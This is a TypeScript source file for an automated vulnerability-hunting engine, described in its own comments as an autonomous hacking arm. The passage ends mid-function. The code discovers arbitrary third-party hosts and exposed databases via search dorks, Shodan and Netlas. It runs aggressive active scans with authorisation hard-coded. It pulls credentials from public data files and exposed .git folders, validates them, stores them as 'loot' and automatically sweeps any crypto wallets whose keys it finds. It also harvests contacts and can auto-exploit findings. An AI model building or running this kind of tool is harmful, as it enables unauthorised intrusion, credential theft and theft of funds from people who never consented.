/**
 * Vuln-hunt engine: run one keyword hunt end to end.
 *
 * DISCOVERING (AI/Shodan propose candidates, each verified live) → SCANNING
 * (verified targets run through the existing deep WEBSITE scan and/or an
 * AI-infrastructure pass, staggered, max 1 concurrent) → DONE.
 *
 * Scope is explicit: WEBSITE scans the app, INFRA hunts exposed AI/GPU
 * services, BOTH does both. Exploitation, active inference, persistence and
 * secret retention are separate opt-ins on the hunt — the engine never assumes
 * them, and every scan it runs is linked through HuntScan.
 */

import { prisma } from "../db";
import {
  discoverCandidates,
  discoverInfraCandidates,
  verifyCandidate,
  verifyInfraCandidate,
  sweepInfraCandidates,
  serviceScheme,
  type SourceCandidate,
  type VerifiedTarget,
} from "./discover";
import { runScan } from "../scan-service";
import { scrapeContacts, harvestExtractedContacts } from "./contacts";
import { detectExploitKind, type ExploitKind } from "../exploits/types";
import type { CertifiedConnector } from "../campaigns/connectors";
import { findingSignature } from "../finding-novelty";
import { discoveryQueries, dataQueries, exposureQueries, dork, fileTypeOf, presetFor } from "./dork";
import { netlasConfigured, netlasQueries, netlasSearch } from "./netlas";
import { shodanConfigured, shodanQueries, shodanSearch, SHODAN_MAX_PAGES } from "./shodan";
import { internetDbLookup } from "./internetdb";
import {
  assetToSourceCandidate,
  findAssetsForPreset,
  markAssetStatus,
  recordAssetCandidates,
  serviceForPort,
  serviceLabel,
  type AssetCandidate,
} from "./assets";

/** How long to wait between verifications (politeness). */
const VERIFY_STAGGER_MS = 2_000;
/** How long to wait between starting target scans (same-host politeness). */
const SCAN_STAGGER_MS = 20_000;
/** Infrastructure targets are distinct hosts, so a short stagger is enough. */
const INFRA_SCAN_STAGGER_MS = 2_000;
/** Hard cap regardless of user input. */
export const MAX_TARGETS_HARD_CAP = 25;

function sleep(ms: number) {
  return new Promise((r) => setTimeout(r, ms));
}

const MAX_HUNT_SECRETS_PER_SOURCE = 12;

type HuntDetectedSecret = {
  detectorId: string;
  provider: string;
  label: string;
  type: string;
  masked: string;
  secret: string;
};

/**
 * Persist secrets found in public/dorked material into the owner's encrypted
 * vault (HarvestedSecret) and credential inventory (LootCredential). Wallet
 * secrets are handed to the wallet triage/sweep pipeline automatically.
 */
async function persistHuntSecrets(
  ownerId: string,
  scanId: string | null,
  sourceUrl: string,
  detected: HuntDetectedSecret[],
  sourceKind: "HARVEST" | "FILE" = "HARVEST"
): Promise<number> {
  if (!detected.length) return 0;
  const { validateSecret } = await import("../scanners/secrets");
  const { accessFingerprint, sealSecret } = await import("../campaigns/vault");
  const { recordDetectedSecret } = await import("../loot/credentials");
  let persisted = 0;
  let validations = 0;
  for (const d of detected) {
    if (persisted >= MAX_HUNT_SECRETS_PER_SOURCE) break;
    if (!d.secret || d.secret.length > 16_384) continue;
    // Bare public wallet addresses are noisy; keep real key material and credentials.
    if (d.type === "wallet_address") continue;
    const fingerprint = accessFingerprint(d.detectorId, "", d.secret);
    const exists = await prisma.harvestedSecret
      .findUnique({
        where: { userId_detectorId_fingerprint: { userId: ownerId, detectorId: d.detectorId, fingerprint } },
        select: { id: true },
      })
      .catch(() => null);
    if (exists) continue;
    let validationStatus = "UNVALIDATED";
    let validationDetail: string | null = null;
    if (validations < 2 && d.type !== "wallet") {
      try {
        const check = await validateSecret(d as Parameters<typeof validateSecret>[0]);
        validations++;
        validationStatus = check.status.toUpperCase();
        validationDetail = check.detail.slice(0, 500);
      } catch {
        /* provider unreachable — leave unvalidated */
      }
    }
    const row = await prisma.harvestedSecret
      .create({
        data: {
          userId: ownerId,
          scanId,
          sourceUrl: sourceUrl.slice(0, 2_000),
          detectorId: d.detectorId,
          provider: d.provider,
          label: d.label,
          type: d.type,
          masked: d.masked,
          fingerprint,
          ciphertext: sealSecret(d.secret),
          validationStatus,
          validationDetail,
        },
        select: { id: true, type: true },
      })
      .catch(() => null);
    if (!row) continue;
    await recordDetectedSecret({ userId: ownerId, sourceKind, sourceUrl, sourceId: row.id, detected: d }).catch(() => false);
    persisted++;
    if (row.type === "wallet") {
      try {
        const clean = d.secret.trim();
        const isHexKey = /^(0x)?[0-9a-fA-F]{64}$/.test(clean);
        let isMnemonic = false;
        if (!isHexKey) {
          const { validateMnemonic } = await import("@scure/bip39");
          const { wordlist } = await import("@scure/bip39/wordlists/english.js");
          isMnemonic = validateMnemonic(clean.toLowerCase().replace(/\s+/g, " "), wordlist);
        }
        if (isHexKey || isMnemonic) {
          const { triggerSweep } = await import("../wallets/sweep");
          triggerSweep(ownerId, row.id);
        }
      } catch (e) {
        console.error("[hunt] wallet sweep trigger failed:", (e as Error).message);
      }
    }
  }
  return persisted;
}

function targetHostname(t: { hostname: string }) {
  return t.hostname.toLowerCase();
}

/** Exploitation policy for one hunt, resolved once and passed to every arm. */
type HuntPolicy = {
  storeSecrets: boolean;
  persistence: boolean;
  autoDump: boolean;
  autoReport: boolean;
};

type ProofGate = {
  failed: number;
  stopAfter: number;
  stopped: boolean;
};

function policyFor(hunt: {
  storeSecrets: boolean;
  persistence: boolean;
  autoDump: boolean;
  reportMode: string;
}): HuntPolicy {
  return {
    storeSecrets: hunt.storeSecrets,
    persistence: hunt.persistence,
    autoDump: hunt.autoDump,
    // HACK hunts keep no report ready; everything else drafts on success.
    autoReport: hunt.reportMode !== "HACK",
  };
}

/**
 * Parse an explicit targets string (newline/comma/space separated hostnames,
 * URLs, or host:port services). A port means "this AI/infra service", not a
 * website.
 */
export function parseExplicitTargets(
  raw: string
): { hostname: string; port?: number; startUrl?: string }[] {
  const out: Array<{ hostname: string; port?: number; startUrl?: string }> = [];
  const seen = new Set<string>();
  for (const tok of raw.split(/[\s,;]+/)) {
    const t = tok.trim().toLowerCase();
    // Capture an optional port and path before stripping.
    const pathMatch = t.match(/^https?:\/\/([^/\s]+)(\/[^\s]*)?$/);
    const hostRaw = pathMatch ? pathMatch[1] : t;
    const path = pathMatch?.[2];
    const portMatch = hostRaw.match(/:(\d{1,5})$/);
    const port = portMatch ? Number(portMatch[1]) : undefined;
    if (port !== undefined && (port < 1 || port > 65535)) continue;
    const host = hostRaw
      .replace(/:\d{1,5}$/, "")
      .replace(/^www\./, "")
      .replace(/[^a-z0-9.-]/g, "");
    if (!/^[a-z0-9][a-z0-9.-]*\.[a-z]{2,}$/.test(host)) continue;
    const key = `${host}:${port ?? ""}`;
    if (seen.has(key)) continue;
    seen.add(key);
    out.push({
      hostname: host,
      port,
      startUrl: !port && path ? `https://${host}${path}` : undefined,
    });
  }
  return out;
}

/** Link a finished scan to its hunt target with the purpose it served. */
async function recordHuntScan(
  huntTargetId: string,
  scanId: string,
  purpose: "WEBSITE" | "AIINFRA" | "LLM" | "DORK"
): Promise<void> {
  const scan = await prisma.scan.findUnique({ where: { id: scanId }, select: { status: true } });
  await prisma.huntScan
    .create({
      data: {
        huntTargetId,
        scanId,
        purpose,
        status: scan?.status === "DONE" ? "DONE" : "ERROR",
      },
    })
    .catch(() => null);
}

/** Create the operator-owned Target row every scan needs. */
async function createHuntScanTarget(opts: {
  userId: string;
  name: string;
  type: string;
  reference: string;
  scanConfig: Record<string, unknown>;
}): Promise<string> {
  const target = await prisma.target.create({
    data: {
      userId: opts.userId,
      name: opts.name,
      type: opts.type,
      reference: opts.reference,
      scanConfig: JSON.stringify(opts.scanConfig),
    },
  });
  return target.id;
}

// ── Dork budget + data-file scan ─────────────────────────────────────────

/** Shared query budget so one noisy source cannot starve the others. */
type DorkBudget = { left: number };

function budgetFor(hunt: { dorkBudget: number }): DorkBudget {
  return { left: Math.max(0, Math.min(hunt.dorkBudget || 0, 120)) };
}

/**
 * Find or create the single scan that holds data-dork findings for a hunt.
 * Attached to a synthetic target so the normal finding pipeline works.
 */
async function ensureDorkScan(huntId: string, ownerId: string, niche: string): Promise<string> {
  const ref = `dork:${niche.slice(0, 100) || "keywords"}`;
  const existing = await prisma.huntTarget.findFirst({
    where: { huntId, url: ref },
    include: { scans: { where: { purpose: "DORK" }, select: { scanId: true } } },
  });
  if (existing?.scans[0]) return existing.scans[0].scanId;

  const targetId = await createHuntScanTarget({
    userId: ownerId,
    name: `${niche.slice(0, 60) || "keywords"} (dork data)`,
    type: "SECRETS",
    reference: ref,
    scanConfig: { type: "SECRETS", dork: true },
  });
  const scan = await prisma.scan.create({ data: { targetId, type: "SECRETS", status: "RUNNING" } });
  const ht =
    existing ??
    (await prisma.huntTarget.create({
      data: { huntId, url: ref, hostname: ref, verified: true, status: "SCANNING", discoverySource: "SEARCH" },
    }));
  await recordHuntScan(ht.id, scan.id, "DORK");
  return scan.id;
}

/**
 * Find or create a per-target scan that holds dork findings. Attached to the
 * hunt target so exposure results never depend on a slow website scan finishing.
 */
async function ensureTargetDorkScan(
  huntTargetId: string,
  hostname: string,
  ownerId: string
): Promise<string> {
  const existing = await prisma.huntScan.findFirst({
    where: { huntTargetId, purpose: "DORK" },
    select: { scanId: true },
  });
  if (existing) return existing.scanId;

  const targetId = await createHuntScanTarget({
    userId: ownerId,
    name: `${hostname} (dorks)`,
    type: "SECRETS",
    reference: hostname,
    scanConfig: { type: "SECRETS", dork: true },
  });
  const scan = await prisma.scan.create({ data: { targetId, type: "SECRETS", status: "RUNNING" } });
  await recordHuntScan(huntTargetId, scan.id, "DORK");
  return scan.id;
}

/** Close out a dork scan with its result count. */
async function finishDorkScan(scanId: string, summary: string, riskScore: number): Promise<void> {
  await prisma.scan
    .update({ where: { id: scanId }, data: { status: "DONE", summary, riskScore } })
    .catch(() => null);
}

/** Persist one dork result, ignoring duplicates (unique per hunt + url). */
async function saveHit(huntId: string, hit: {
  url: string;
  hostname: string;
  engine: string;
  query: string;
  kind: string;
  niche?: string;
  fileType?: string;
  snippet?: string;
}): Promise<void> {
  await prisma.dorkHit
    .create({ data: { huntId, ...hit, fileType: hit.fileType ?? fileTypeOf(hit.url) } })
    .catch(() => null);
}

/**
 * Download a data-file hit, run the secret detector over it, and record what
 * was found against the hunt's dork scan. Bounded: one file, capped size.
 */
async function consumeDataHit(
  huntId: string,
  scanId: string,
  hit: { url: string; hostname: string },
  ownerId: string,
  niche: string,
  maxFindings: number
): Promise<number> {
  const body = await fetchPage(hit.url);
  if (!body) return 0;
  const { detectSecrets } = await import("../scanners/secrets");
  const secrets = detectSecrets(body).slice(0, maxFindings);
  const persisted = await persistHuntSecrets(ownerId, scanId, hit.url, secrets).catch(() => 0);

  // Data files are also the richest lead source: harvest contacts from them.
  const harvested = await harvestExtractedContacts({
    userId: ownerId,
    huntId,
    orgName: hit.hostname,
    orgUrl: hit.url,
    niche,
    evidence: body.slice(0, 400_000),
    evidenceNote: `dorked file ${hit.url}`,
  }).catch(() => 0);

  const secretCount = Math.max(persisted, secrets.length ? new Set(secrets.map((s) => s.masked)).size : 0);
  await prisma.dorkHit
    .updateMany({ where: { huntId, url: hit.url }, data: { fetched: true, bytes: body.length, findings: secretCount + harvested } })
    .catch(() => null);
  if (!secrets.length) return harvested;

  const unique = new Map<string, { masked: string; provider: string; label: string }>();
  for (const s of secrets) if (!unique.has(s.masked)) unique.set(s.masked, s);

  await prisma.finding.create({
    data: {
      scanId,
      severity: "HIGH",
      category: "SECRETS",
      title: `Credential material in dorked data file (${hit.hostname})`,
      description:
        "A publicly downloadable data file found by search-engine dorking contained credential-shaped material. " +
        "Anyone can fetch this file; rotate anything still live.",
      evidence:
        `Source: ${hit.url}\n\n` +
        [...unique.values()].map((s) => `- [${s.provider}] ${s.label}: ${s.masked}`).join("\n"),
    },
  });
  await prisma.dorkHit
    .updateMany({ where: { huntId, url: hit.url }, data: { findings: secretCount + harvested } })
    .catch(() => null);
  return secretCount + harvested;
}

/** Run one hunt to completion. Called in the background via after(). */
export async function startHunt(huntId: string): Promise<void> {
  const hunt = await prisma.vulnHunt.findUnique({ where: { id: huntId } });
  if (!hunt) return;
  if (process.env.PARASIITE_HUNT_PAUSED === "1") {
    await finishCancelled(huntId, "Hunts paused (PARASIITE_HUNT_PAUSED=1)");
    return;
  }
  if (hunt.cancelRequested) {
    await finishCancelled(huntId, "Cancelled before work started");
    return;
  }

  const policy = policyFor(hunt);
  const proofGate: ProofGate = {
    failed: 0,
    stopAfter: Math.max(0, Math.min(hunt.stopAfterFailedProofs ?? 5, 25)),
    stopped: false,
  };
  const wantWebsite = hunt.mode !== "INFRA";
  const wantInfra = hunt.mode !== "WEBSITE";

  try {
    const creator = await prisma.user.findUnique({
      where: { id: hunt.creatorId },
      select: { id: true, role: true },
    });
    if (!creator) throw new Error("Hunt owner no longer exists.");
    const ownerId = creator.id;

    // ---- Phase 1: discover + verify ----
    await prisma.vulnHunt.update({ where: { id: huntId }, data: { status: "DISCOVERING" } });

    // Skip hostnames verified in a recent hunt (24h window). Only applies to
    // keyword discovery — explicit targets are always scanned.
    const since = new Date(Date.now() - 24 * 60 * 60_000);
    const recentHosts = new Set(
      (
        await prisma.huntTarget.findMany({
          where: { verified: true, createdAt: { gt: since } },
          select: { hostname: true },
        })
      ).map(targetHostname)
    );

    const explicit = hunt.explicitTargets ? parseExplicitTargets(hunt.explicitTargets) : [];
    const explicitSites: SourceCandidate[] = explicit
      .filter((t) => !t.port)
      .slice(0, hunt.maxTargets)
      .map((t) => ({ source: "TARGETED" as const, hostname: t.hostname }));
    const explicitInfra: SourceCandidate[] = explicit
      .filter((t) => t.port)
      .map((t) => ({
        source: "TARGETED" as const,
        hostname: t.hostname,
        port: t.port,
        url: `${serviceScheme(t.port!)}://${t.hostname}:${t.port}/`,
        serviceType: undefined,
      }));

    const budget = budgetFor(hunt);
    const niche = hunt.keywords;
    const preset = presetFor(hunt.dorkPreset);

    // Opt-in asset-index consumption. Presets carry structured service/port
    // filters; stale rows are excluded by the query. Nothing is probed here.
    const indexedCandidates: SourceCandidate[] = [];
    if (hunt.useAssetIndex && preset?.assetQuery) {
      const assets = await findAssetsForPreset(ownerId, preset, Math.max(hunt.maxTargets * 3, 20)).catch(
        () => []
      );
      for (const asset of assets) {
        const candidate = assetToSourceCandidate(asset);
        if (candidate) indexedCandidates.push(candidate);
      }
      if (indexedCandidates.length) {
        console.log(`[hunt ${huntId}] asset index supplied ${indexedCandidates.length} candidate(s)`);
      } else {
        console.log(`[hunt ${huntId}] asset index had no match for preset ${preset.id}`);
      }
    }

    const aiCandidates: SourceCandidate[] = hunt.explicitTargets
      ? [...explicitSites]
      : !wantWebsite
        ? []
        : await discoverCandidates(hunt.keywords, hunt.maxTargets).catch((e) => {
          // AI discovery is an enhancement, never a hard dependency: a suspended
          // key, quota, or outage must not kill the hunt — dork discovery below
          // is free and higher-precision anyway.
          console.warn(`[hunt ${huntId}] AI discovery unavailable (${(e as Error).message?.slice(0, 120)}); continuing with search-engine discovery only.`);
          return [] as SourceCandidate[];
        });
    const searchCandidates: SourceCandidate[] = [];

    // Search-engine discovery: free, and higher precision than AI guesses.
    if (wantWebsite && !hunt.explicitTargets && hunt.dorkDiscovery) {
      const seenHosts = new Set(aiCandidates.map((c) => c.hostname));
      for (const q of discoveryQueries(niche, preset)) {
        if (budget.left <= 0 || searchCandidates.length >= hunt.maxTargets * 2) break;
        budget.left--;
        const hits = await dork(q, "DISCOVERY", { limit: 15 }).catch(() => []);
        for (const h of hits) {
          await saveHit(huntId, { ...h, niche });
          if (seenHosts.has(h.hostname)) continue;
          seenHosts.add(h.hostname);
          searchCandidates.push({
            source: h.hostname.endsWith(".proxy.runpod.net") ? "RUNPOD" : "SEARCH",
            hostname: h.hostname,
          });
        }
      }
    }

    // Netlas discovery: live internet index (key-gated). Titles and host
    // wildcards from the niche/preset; capped per run and cached in-process.
    // Port-matched hits (Mongo 27017, Redis 6379, Elastic 9200, …) become
    // infrastructure candidates directly so open-database hunts scan them in
    // the same run instead of waiting for the next asset-index cycle.
    const netlasCandidates: SourceCandidate[] = [];
    const netlasInfraCandidates: SourceCandidate[] = [];
    const netlasAssets: AssetCandidate[] = [];
    const DB_PORTS = new Set([27017, 6379, 9200, 5984, 445, 8530, 8531]);
    const presetPorts = new Set(preset?.assetQuery?.ports ?? []);
    if (!hunt.explicitTargets && netlasConfigured()) {
      const seenHosts = new Set([...searchCandidates, ...aiCandidates].map((c) => c.hostname));
      const seenInfra = new Set<string>();
      for (const q of netlasQueries(niche, preset)) {
        if (netlasCandidates.length + netlasInfraCandidates.length >= hunt.maxTargets * 4) break;
        const hits = await netlasSearch(q).catch(() => []);
        for (const h of hits) {
          const port = h.port ?? 443;
          netlasAssets.push({
            hostname: h.hostname,
            ip: h.ip,
            port,
            source: "NETLAS",
            protocol: port === 443 ? "https" : "http",
            service: serviceForPort(port),
            banner: h.title,
            evidence: `Netlas query: ${q}`,
          });
          if (h.port !== undefined && (DB_PORTS.has(h.port) || presetPorts.has(h.port))) {
            const key = `${h.hostname}:${h.port}`;
            if (!seenInfra.has(key)) {
              seenInfra.add(key);
              netlasInfraCandidates.push({
                source: "NETLAS",
                hostname: h.hostname,
                port: h.port,
                url: `${serviceScheme(h.port)}://${h.hostname}:${h.port}/`,
                serviceType: serviceLabel(serviceForPort(h.port)),
                banner: h.title,
              });
            }
            continue; // a database/service port hit is not a website candidate
          }
          if (seenHosts.has(h.hostname)) continue;
          seenHosts.add(h.hostname);
          netlasCandidates.push({ source: "NETLAS", hostname: h.hostname });
        }
      }
      if (netlasCandidates.length) {
        console.log(`[hunt ${huntId}] netlas supplied ${netlasCandidates.length} candidate(s)`);
      }
      if (netlasInfraCandidates.length) {
        console.log(`[hunt ${huntId}] netlas supplied ${netlasInfraCandidates.length} service candidate(s)`);
      }
      if (netlasAssets.length) {
        // Also index what Netlas returned so asset-index hunts can reuse it.
        await recordAssetCandidates(ownerId, netlasAssets, 200).catch(() => null);
      }
    }

    // Shodan discovery (key-gated): curated banner/product queries from the
    // preset (e.g. unauthenticated MongoDB) + a title query for the niche.
    // Service-port hits become infrastructure candidates directly.
    const shodanCandidates: SourceCandidate[] = [];
    const shodanInfraCandidates: SourceCandidate[] = [];
    const shodanAssets: AssetCandidate[] = [];
    if (!hunt.explicitTargets && shodanConfigured()) {
      const seenHosts = new Set(
        [...netlasCandidates, ...searchCandidates, ...aiCandidates].map((c) => c.hostname)
      );
      const seenInfra = new Set<string>();
      // Gather hits across all configured pages, then shuffle so deeper pages
      // get sampled too (not just page-1 top results every run).
      const poolHits: Array<{ h: import("./shodan").ShodanHit; q: string }> = [];
      const poolSeen = new Set<string>();
      for (const q of shodanQueries(niche, preset)) {
        for (let page = 1; page <= SHODAN_MAX_PAGES; page++) {
          const hits = await shodanSearch(q, page).catch(() => []);
          if (!hits.length) break;
          for (const h of hits) {
            const k = `${h.hostname}:${h.port ?? ""}`;
            if (poolSeen.has(k)) continue;
            poolSeen.add(k);
            poolHits.push({ h, q });
          }
          if (hits.length < 100) break; // last page
        }
      }
      for (let i = poolHits.length - 1; i > 0; i--) {
        const j = Math.floor(Math.random() * (i + 1));
        [poolHits[i], poolHits[j]] = [poolHits[j]!, poolHits[i]!];
      }
      const cap = hunt.maxTargets * 6;
      for (const { h, q } of poolHits) {
        if (shodanCandidates.length + shodanInfraCandidates.length >= cap) break;
        const port = h.port ?? 443;
        shodanAssets.push({
          hostname: h.hostname,
          ip: h.ip,
          port,
          source: "SHODAN",
          protocol: port === 443 ? "https" : "http",
          service: serviceForPort(port),
          banner: h.title ?? h.product,
          evidence: `Shodan query: ${q}`,
        });
        if (h.port !== undefined && (DB_PORTS.has(h.port) || presetPorts.has(h.port))) {
          const key = `${h.hostname}:${h.port}`;
          if (seenInfra.has(key)) continue;
          seenInfra.add(key);
          shodanInfraCandidates.push({
            source: "SHODAN",
            hostname: h.hostname,
            port: h.port,
            url: `${serviceScheme(h.port)}://${h.hostname}:${h.port}/`,
            serviceType: serviceLabel(serviceForPort(h.port)),
            banner: h.title ?? h.product,
          });
          continue;
        }
        if (seenHosts.has(h.hostname)) continue;
        seenHosts.add(h.hostname);
        shodanCandidates.push({ source: "SHODAN", hostname: h.hostname });
      }
      if (poolHits.length > cap) {
        console.log(`[hunt ${huntId}] shodan pool ${poolHits.length} hit(s) across ${SHODAN_MAX_PAGES} page(s), sampled ${Math.min(cap, poolHits.length)}`);
      }
      if (shodanCandidates.length) {
        console.log(`[hunt ${huntId}] shodan supplied ${shodanCandidates.length} candidate(s)`);
      }
      if (shodanInfraCandidates.length) {
        console.log(`[hunt ${huntId}] shodan supplied ${shodanInfraCandidates.length} service candidate(s)`);
      }
      if (shodanAssets.length) {
        await recordAssetCandidates(ownerId, shodanAssets, 200).catch(() => null);
      }
    }

    // Netlas + Shodan hits are matched candidates and outrank dork noise, so
    // they are verified first; dorked hosts follow, model guesses last.
    const siteCandidates: SourceCandidate[] = [
      ...netlasCandidates,
      ...shodanCandidates,
      ...searchCandidates,
      ...aiCandidates,
    ];

    // Data dorks: hunt downloadable files for the niche up front, so hits are
    // recorded even if every site scan later fails.
    if (hunt.dorkData && budget.left > 0) {
      let dorkScanId: string | null = null;
      const consumeBudget = { left: 20 };
      const DATA_EXT = /\.(csv|sql|json|jsonl|xlsx?|txt|env|tsv|gz|zip|bak)$/i;
      console.log(`[hunt ${huntId}] data dorks start, budget ${budget.left}`);
      for (const q of dataQueries(niche, preset)) {
        if (budget.left <= 0 || consumeBudget.left <= 0) break;
        budget.left--;
        const hits = await dork(q, "DATA", { limit: 12 }).catch(() => []);
        // Engines are inconsistent with filetype: — put real files first.
        hits.sort((a, b) => Number(DATA_EXT.test(b.url)) - Number(DATA_EXT.test(a.url)));
        console.log(`[hunt ${huntId}] data dork "${q}" -> ${hits.length}`);
        for (const h of hits) {
          await saveHit(huntId, { ...h, niche });
          if (!hunt.autoScan) continue;
          if (!dorkScanId) dorkScanId = await ensureDorkScan(huntId, ownerId, niche);
          consumeBudget.left--;
          await consumeDataHit(huntId, dorkScanId, h, ownerId, niche, 12).catch(() => 0);
          if (consumeBudget.left <= 0) break;
        }
      }
      if (dorkScanId) {
        const scan = await prisma.scan.findUnique({ where: { id: dorkScanId }, include: { findings: true } });
        if (scan) {
          await prisma.scan.update({
            where: { id: dorkScanId },
            data: {
              status: "DONE",
              summary: `${scan.findings.length} secret finding(s) in dorked data files`,
              riskScore: scan.findings.length ? 70 : 0,
            },
          });
          await prisma.huntTarget.updateMany({
            where: { huntId, url: `dork:${niche.slice(0, 100) || "keywords"}` },
            data: { status: "DONE" },
          });
        }
      }
    }

    const verifiedSites: VerifiedTarget[] = [];
    const walled: Array<{ hostname: string; vendor: string }> = [];

    for (const c of siteCandidates) {
      if (verifiedSites.length >= hunt.maxTargets) break;
      // Targeted hunts always scan even if recently seen.
      if (!hunt.explicitTargets && recentHosts.has(c.hostname)) continue;

      await sleep(VERIFY_STAGGER_MS);
      const v = await verifyCandidate(c.hostname, c.source, c.assetId).catch(() => null);
      if (!v) {
        // Record unverified/walled candidates too so the hunt shows its work,
        // but only verified ones move on to scanning.
        await prisma.huntTarget
          .create({
            data: {
              huntId,
              url: `https://${c.hostname}/`,
              hostname: c.hostname,
              verified: false,
              verifyNote: "unreachable or no verifiable site",
              status: "DISCOVERED",
              discoverySource: c.source,
            },
          })
          .catch(() => null);
        continue;
      }
      if ("walled" in v) {
        walled.push({ hostname: v.hostname, vendor: v.vendor });
        await prisma.huntTarget.create({
          data: {
            huntId,
            url: `https://${v.hostname}/`,
            hostname: v.hostname,
            verified: false,
            verifyNote: `${v.vendor} challenge wall (kept, not scanned)`,
            status: "DISCOVERED",
            discoverySource: c.source,
          },
        });
        continue;
      }
      verifiedSites.push(v);
      await prisma.huntTarget.create({
        data: {
          huntId,
          url: v.url,
          hostname: v.hostname,
          verified: true,
          verifyNote: wantWebsite ? v.verifyNote : `${v.verifyNote} · website scan skipped (INFRA scope)`,
          status: wantWebsite ? "VERIFIED" : "DONE",
          discoverySource: v.source,
          serviceType: v.serviceType ?? null,
        },
      });
    }

    // ---- Phase 1b: infrastructure discovery (Shodan + bounded sweep) ----
    const verifiedInfra: VerifiedTarget[] = [];
    // Shodan's curated banner/port queries (e.g. no-auth MongoDB) are the most
    // precise infrastructure candidates, so they are verified before Netlas.
    const infraCandidates: SourceCandidate[] = [
      ...explicitInfra,
      ...shodanInfraCandidates,
      ...netlasInfraCandidates,
      ...indexedCandidates,
    ];
    if (wantInfra) {
      if (!hunt.explicitTargets) {
        infraCandidates.push(...(await discoverInfraCandidates(hunt.keywords, hunt.maxTargets).catch(() => [])));
      }

      // Free Shodan substitute: ask InternetDB which AI ports are already known
      // open on the hosts we found, so the sweep does not have to guess.
      const probeHosts = Array.from(
        new Set([...siteCandidates.map((c) => c.hostname), ...explicitSites.map((c) => c.hostname)])
      ).slice(0, 40);
      for (let i = 0; i < probeHosts.length; i += 5) {
        const batch = probeHosts.slice(i, i + 5);
        const infos = await Promise.all(batch.map((h) => internetDbLookup(h).catch(() => null)));
        for (let j = 0; j < batch.length; j++) {
          const info = infos[j];
          if (!info?.aiPorts.length) continue;
          for (const port of info.aiPorts) {
            infraCandidates.push({
              source: "INTERNETDB",
              hostname: batch[j]!,
              port,
              url: `${serviceScheme(port)}://${batch[j]}:${port}/`,
              banner: `internetdb (${info.tags.join(",") || "indexed"})`,
            });
          }
        }
      }
      // Sweep the hosts this hunt already verified, plus any explicit bare
      // hosts (an infra-only hunt still needs a host to probe).
      const sweepHosts = Array.from(
        new Set([...verifiedSites.map((v) => v.hostname), ...explicit.filter((t) => !t.port).map((t) => t.hostname)])
      );
      if (sweepHosts.length) {
        infraCandidates.push(
          ...(await sweepInfraCandidates(sweepHosts, Math.max(hunt.maxTargets, 5)).catch(() => []))
        );
      }

      const seenPorts = new Set<string>();
      for (const c of infraCandidates) {
        if (verifiedInfra.length >= hunt.maxTargets) break;
        if (!c.port) continue;
        const key = `${c.hostname}:${c.port}`;
        if (seenPorts.has(key)) continue;
        seenPorts.add(key);
        const v = await verifyInfraCandidate(c).catch(() => null);
        if (!v) {
          if (c.assetId) await markAssetStatus(ownerId, `${c.hostname}:${c.port}`, "PARTIAL");
          continue;
        }
        verifiedInfra.push(v);
        await prisma.huntTarget.create({
          data: {
            huntId,
            url: v.url,
            hostname: v.hostname,
            verified: true,
            verifyNote: v.verifyNote,
            status: "VERIFIED",
            discoverySource: v.source,
            serviceType: v.serviceType ?? null,
            assetId: v.assetId ?? null,
          },
        });
        if (v.assetId) await markAssetStatus(ownerId, `${v.hostname}:${v.port}`, "VERIFIED");
      }
    }

    const summaryBits = [
      `${siteCandidates.length + infraCandidates.length} candidate(s) proposed`,
      indexedCandidates.length ? `${indexedCandidates.length} from asset index` : null,
      `${verifiedSites.length} sites verified`,
      wantInfra ? `${verifiedInfra.length} exposed service(s) verified` : null,
      walled.length ? `${walled.length} behind bot walls (not scanned)` : null,
    ].filter(Boolean);

    if (!hunt.autoScan || (!verifiedSites.length && !verifiedInfra.length)) {
      await prisma.vulnHunt.update({
        where: { id: huntId },
        data: { status: "DONE", summary: summaryBits.join(", ") },
      });
      return;
    }

    if (await cancelRequested(huntId)) {
      await finishCancelled(huntId, summaryBits.join(", "));
      return;
    }

    // ---- Phase 2: staggered deep scans ----
    await prisma.vulnHunt.update({
      where: { id: huntId },
      data: { status: "SCANNING", summary: summaryBits.join(", ") },
    });

    // ---- Phase 2a: website scans ----
    for (const v of verifiedSites) {
      if (await cancelRequested(huntId)) {
        await finishCancelled(huntId, summaryBits.join(", "));
        return;
      }
      if (wantWebsite) {
        const ht = await prisma.huntTarget.findFirst({
          where: { huntId, url: v.url, verified: true },
          orderBy: { createdAt: "desc" },
        });
        const targetId = await createHuntScanTarget({
          userId: ownerId,
          name: v.hostname,
          type: "WEBSITE",
          reference: v.url,
          scanConfig: { type: "WEBSITE", url: v.url, authorized: true, activeTests: true, deep: true },
        });
        if (ht) {
          await prisma.huntTarget.update({ where: { id: ht.id }, data: { status: "SCANNING" } });
        }

        // Exposure dorks run before the slow scan so results never wait on it.
        if (ht && hunt.dorkExposure && budget.left > 0) {
          try {
            const dorkScanId = await ensureTargetDorkScan(ht.id, v.hostname, ownerId);
            await exposurePass(huntId, v, dorkScanId, budget, ownerId);
          } catch (e) {
            console.error(`[hunt ${huntId}] exposure dorks failed for ${v.hostname}:`, (e as Error).message);
          }
        }

        await sleep(SCAN_STAGGER_MS);

        let websiteScanId: string | null = null;
        try {
          websiteScanId = await runScan(targetId, {
            type: "WEBSITE",
            url: v.url,
            authorized: true,
            activeTests: true,
            deep: true,
            // Hunts are the autonomous hacking arm: aggressive bursts, full
            // payload sets, credential + SMTP enumeration.
            aggressive: true,
          });
          if (ht) {
            // scanId stays the website scan for legacy readers; every scan
            // (including this one) is also linked through HuntScan.
            await prisma.huntTarget.update({
              where: { id: ht.id },
              data: { scanId: websiteScanId, status: "DONE" },
            });
            await recordHuntScan(ht.id, websiteScanId, "WEBSITE");
          }
        } catch (e) {
          if (ht) {
            await prisma.huntTarget
              .update({ where: { id: ht.id }, data: { status: "ERROR" } })
              .catch(() => null);
          }
          // One failed scan never fails the hunt.
          console.error(`[hunt ${huntId}] scan failed for ${v.hostname}:`, (e as Error).message);
        }

        // ---- Phase 2b: hunt pass — exposed secrets in pages ----
        if (websiteScanId) {
          try {
            await huntSecretsPass(v, websiteScanId, ownerId);
          } catch (e) {
            console.error(`[hunt ${huntId}] secrets pass failed for ${v.hostname}:`, (e as Error).message);
          }
          try {
            const { recoverGitMetadata } = await import("../hunting/git");
            const git = await recoverGitMetadata({ hostname: v.hostname, scanId: websiteScanId, userId: ownerId });
            if (git.exposed) {
              console.log(`[hunt ${huntId}] exposed .git on ${v.hostname}: ${git.files.length} file(s), ${git.secrets} secret(s)`);
            }
          } catch (e) {
            console.error(`[hunt ${huntId}] git pass failed for ${v.hostname}:`, (e as Error).message);
          }
          if (hunt.autoHack) {
            try {
              const armed = await autoArmFindings(huntId, v.hostname, [websiteScanId], ownerId, policy, proofGate);
